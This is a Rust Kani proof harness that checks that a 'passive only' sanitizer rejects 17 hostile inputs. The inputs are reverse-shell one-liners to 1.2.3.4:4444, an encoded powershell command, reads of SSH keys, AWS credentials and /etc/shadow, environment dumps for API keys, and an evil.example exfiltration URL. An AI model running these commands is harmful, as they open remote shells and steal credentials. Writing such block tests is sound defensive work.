use super::*;

#[kani::proof]
#[kani::unwind(64)]
pub fn verify_passive_sanitizer_blocks_active_offense() {
    let choice: u8 = kani::any();
    kani::assume(choice < 17);
    let sample = match choice {
        0 => "/dev/tcp/1.2.3.4/4444",
        1 => "nc -e /bin/sh 1.2.3.4 4444",
        2 => "ncat 1.2.3.4 4444",
        3 => "mkfifo /tmp/p",
        4 => "bash -i >& /dev/tcp/1.2.3.4/4444",
        5 => "sh -i",
        6 => "python -c 'import socket'",
        7 => "powershell -enc SQBFAFgA",
        8 => "cat ~/.ssh/id_rsa",
        9 => "cat ~/.aws/credentials",
        10 => "cat /etc/shadow",
        11 => "id_rsa",
        12 => "printenv",
        13 => "env | grep KEY",
        14 => "OPENAI_API_KEY",
        15 => "ANTHROPIC_API_KEY",
        _ => "http://evil.example/exfil",
    };
    let res = PassiveOnlySanitizer::sanitize(sample, "http://127.0.0.1:8080");
    assert!(res.is_err());
}
